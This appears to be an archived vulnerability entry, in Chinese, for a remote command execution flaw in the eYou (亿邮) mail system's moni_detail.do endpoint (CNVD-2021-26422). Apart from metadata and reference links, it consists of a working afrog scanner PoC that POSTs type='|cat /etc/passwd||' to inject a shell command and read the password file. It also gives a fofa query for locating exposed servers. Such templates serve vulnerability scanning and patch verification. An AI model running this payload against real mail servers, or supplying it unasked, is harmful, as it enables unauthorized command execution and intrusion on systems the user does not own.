---
title: 'eyou-mail-moni-detail-rce: 亿邮电子邮件系统 moni_detail.do 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 亿邮电子邮件系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/eyou-mail-moni-detail-rce.yaml
biupoc_url: https://poc.biu.life/ti/TqhKTo981yhBn6KgrPIF1ZMJWZ5TTaS0bWgmRTBU9D0dHT_7bjW58btdmrRX3Pbz7G3trwH52OHGlhGa0ZJTdKav46pdw948a0xdN2hcxLPHEUjzw0p_F-g-OmYgqBaQGP5-3nT4u3He5cBuGY0
references:
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E4%BA%BF%E9%82%AE%E7%94%B5%E5%AD%90%E9%82%AE%E4%BB%B6%E7%B3%BB%E7%BB%9F%20moni_detail.do%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/vuldb/detail/09040f4e-225c-4767-903a-93083ff7b678
- https://www.o2oxy.cn/3404.html
- https://bbs.huaweicloud.com/blogs/403460
- https://peiqi.wgpsec.org/wiki/webapp/%E4%BA%BF%E9%82%AE/%E4%BA%BF%E9%82%AE%E7%94%B5%E5%AD%90%E9%82%AE%E4%BB%B6%E7%B3%BB%E7%BB%9F%20moni_detail.do%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://developer.aliyun.com/article/1260374
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-26422
- https://www.secrss.com/articles/30426
- https://qkl.seebug.org/vuldb/ssvid-99216
- https://www.ddpoc.com/DVB-2021-2386.html
- https://github.com/SexyBeast233/SecBooks/blob/main/%E3%80%90%E5%85%AC%E4%BC%97%E5%8F%B7%E6%96%87%E7%AB%A0%E3%80%91bugs/%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%EF%BC%9A%E4%BA%BF%E9%82%AE%E7%94%B5%E5%AD%90%E9%82%AE%E4%BB%B6%E7%B3%BB%E7%BB%9F%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.md
- https://cloud.tencent.com/developer/article/2070001
- https://cn-sec.com/archives/2495412.html
- https://github.com/Tas9er/EYouMailRCE
---

# eyou-mail-moni-detail-rce: 亿邮电子邮件系统 moni_detail.do 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TqhKTo981yhBn6KgrPIF1ZMJWZ5TTaS0bWgmRTBU9D0dHT_7bjW58btdmrRX3Pbz7G3trwH52OHGlhGa0ZJTdKav46pdw948a0xdN2hcxLPHEUjzw0p_F-g-OmYgqBaQGP5-3nT4u3He5cBuGY0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：亿邮电子邮件系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

亿邮电子邮件系统 存在远程命令执行漏洞，攻击者可以执行任意命令fofa: body="亿邮电子邮件系统"

## PoC

```yaml
id: eyou-mail-moni-detail-rce

info:
  name: 亿邮电子邮件系统 moni_detail.do 远程命令执行漏洞
  author: zan8in
  severity: critical
  description: |-
    亿邮电子邮件系统 存在远程命令执行漏洞，攻击者可以执行任意命令
    fofa: body="亿邮电子邮件系统"
  reference:
    - https://github.com/ltfafei/my_POC/blob/master/CNVD-2021-26422_eYouMail/CNVD-2021-26422_eYouMail_RCE_POC.py
    - https://github.com/EdgeSecurityTeam/Vulnerability/blob/main/%E4%BA%BF%E9%82%AE%E9%82%AE%E4%BB%B6%E7%B3%BB%E7%BB%9F%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%20(CNVD-2021-26422).md
  tags: eyoumail,rce,cnvd,cnvd2021
  created: 2023/11/14

rules:
  r0:
    request:
      method: POST
      path: /webadm/?q=moni_detail.do&action=gragh
      body: |
        type='|cat /etc/passwd||'
    expression: response.status == 200 &&  "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_eyou-mail-moni-detail-rce-亿邮电子邮件系统-moni-detail-do-远程命令执行漏洞.yaml`](../../pocs/2025/2025_eyou-mail-moni-detail-rce-亿邮电子邮件系统-moni-detail-do-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/eyou-mail-moni-detail-rce.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E4%BA%BF%E9%82%AE%E7%94%B5%E5%AD%90%E9%82%AE%E4%BB%B6%E7%B3%BB%E7%BB%9F%20moni_detail.do%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/vuldb/detail/09040f4e-225c-4767-903a-93083ff7b678
- https://www.o2oxy.cn/3404.html
- https://bbs.huaweicloud.com/blogs/403460
- https://peiqi.wgpsec.org/wiki/webapp/%E4%BA%BF%E9%82%AE/%E4%BA%BF%E9%82%AE%E7%94%B5%E5%AD%90%E9%82%AE%E4%BB%B6%E7%B3%BB%E7%BB%9F%20moni_detail.do%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://developer.aliyun.com/article/1260374
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-26422
- https://www.secrss.com/articles/30426
- https://qkl.seebug.org/vuldb/ssvid-99216
- https://www.ddpoc.com/DVB-2021-2386.html
- https://github.com/SexyBeast233/SecBooks/blob/main/%E3%80%90%E5%85%AC%E4%BC%97%E5%8F%B7%E6%96%87%E7%AB%A0%E3%80%91bugs/%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%EF%BC%9A%E4%BA%BF%E9%82%AE%E7%94%B5%E5%AD%90%E9%82%AE%E4%BB%B6%E7%B3%BB%E7%BB%9F%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.md
- https://cloud.tencent.com/developer/article/2070001
- https://cn-sec.com/archives/2495412.html
- https://github.com/Tas9er/EYouMailRCE
